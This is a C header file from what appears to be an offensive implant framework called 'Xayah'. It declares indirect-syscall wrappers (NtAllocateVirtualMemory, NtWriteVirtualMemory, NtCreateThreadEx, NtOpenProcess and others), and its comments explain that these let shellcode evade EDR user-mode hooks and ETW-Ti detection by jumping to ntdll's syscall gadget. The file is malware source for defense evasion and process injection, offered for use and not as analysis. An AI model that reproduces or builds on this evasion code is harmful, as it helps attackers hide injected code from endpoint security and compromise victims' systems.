/* Syscall.h: Indirect syscall interface
 *
 * SyscallInit() must be called once from XayahInit() after ntdll is located.
 * After that, the Sys* wrappers below replace direct Instance->Win32 calls
 * for any function that EDRs commonly hook in user-mode ntdll stubs.
 *
 * Why indirect?
 *   Direct syscall: the kernel / ETW-Ti sees RIP inside our shellcode → flagged.
 *   Indirect syscall: we JMP to ntdll's own "syscall; ret" gadget →
 *     RIP points to ntdll → indistinguishable from a legitimate call.
 */

#ifndef XAYAH_SYSCALL_H
#define XAYAH_SYSCALL_H

#include <windows.h>
#include <Macros.h>
#include <Native.h>

/* ------------------------------------------------------------------ */
/* Initialisation                                                      */
/* ------------------------------------------------------------------ */

/* Walk ntdll EAT, sort Nt* by address (FreshyCalls), assign SSNs,
 * find the "syscall; ret" gadget.  Returns TRUE on success. */
BOOL SyscallInit( VOID );

/* ------------------------------------------------------------------ */
/* Indirect syscall stubs: defined in Syscall.asm                    */
/* Called exactly like their ntdll counterparts.                       */
/* ------------------------------------------------------------------ */

NTSTATUS SysNtProtectVirtualMemory(
    HANDLE   ProcessHandle,
    PVOID   *BaseAddress,
    PSIZE_T  RegionSize,
    ULONG    NewProtect,
    PULONG   OldProtect
);

NTSTATUS SysNtDelayExecution(
    BOOLEAN        Alertable,
    PLARGE_INTEGER DelayInterval
);

NTSTATUS SysNtAllocateVirtualMemory(
    HANDLE     ProcessHandle,
    PVOID     *BaseAddress,
    ULONG_PTR  ZeroBits,
    PSIZE_T    RegionSize,
    ULONG      AllocationType,
    ULONG      Protect
);

NTSTATUS SysNtFreeVirtualMemory(
    HANDLE  ProcessHandle,
    PVOID  *BaseAddress,
    PSIZE_T RegionSize,
    ULONG   FreeType
);

NTSTATUS SysNtCreateThreadEx(
    PHANDLE     ThreadHandle,
    ACCESS_MASK DesiredAccess,
    PVOID       ObjectAttributes,
    HANDLE      ProcessHandle,
    PVOID       StartRoutine,
    PVOID       Argument,
    ULONG       CreateFlags,
    SIZE_T      ZeroBits,
    SIZE_T      StackSize,
    SIZE_T      MaximumStackSize,
    PVOID       AttributeList
);

NTSTATUS SysNtWriteVirtualMemory(
    HANDLE  ProcessHandle,
    PVOID   BaseAddress,
    PVOID   Buffer,
    SIZE_T  NumberOfBytesToWrite,
    PSIZE_T NumberOfBytesWritten
);

NTSTATUS SysNtOpenProcess(
    PHANDLE            ProcessHandle,
    ACCESS_MASK        DesiredAccess,
    POBJECT_ATTRIBUTES ObjectAttributes,
    PCLIENT_ID         ClientId
);

NTSTATUS SysNtClose(
    HANDLE Handle
);

#endif /* XAYAH_SYSCALL_H */
